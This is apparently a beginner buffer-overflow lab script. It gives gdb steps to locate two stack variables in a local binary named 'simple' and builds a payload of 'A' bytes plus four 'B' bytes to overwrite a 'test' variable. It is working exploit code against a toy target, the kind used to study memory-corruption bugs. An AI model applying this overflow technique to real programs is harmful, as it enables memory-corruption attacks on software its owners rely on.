"""
gdb ./simple
# Set a breakpoint after variables are initialized
(gdb) break main
(gdb) run

# Step through until after test = 0
(gdb) next
(gdb) next
(gdb) next

# Find the addresses
(gdb) print &buffer
(gdb) print &test

# Or examine them directly
(gdb) info locals
"""

# Address information from pwndbg
buffer_addr = 0xffffc58c
test_addr = 0xffffc60c

# Calculate the offset between buffer and test variable
offset = test_addr - buffer_addr
print(f"Buffer address: {hex(buffer_addr)}")
print(f"Test address: {hex(test_addr)}")
print(f"Offset (bytes to fill): {offset}")

# Create payload
# Fill the buffer up to the test variable
payload = b'A' * offset

# Overwrite 'test' with a non-zero value (4 bytes for 32-bit int)
payload += b'B' * 4

print(f"\nPayload length: {len(payload)} bytes")
print(f"Payload: {payload}")
print(f"\nPayload breakdown:")
print(f"  - {offset} bytes of 'A' to fill buffer")
print(f"  - 4 bytes of 'B' to overwrite test variable")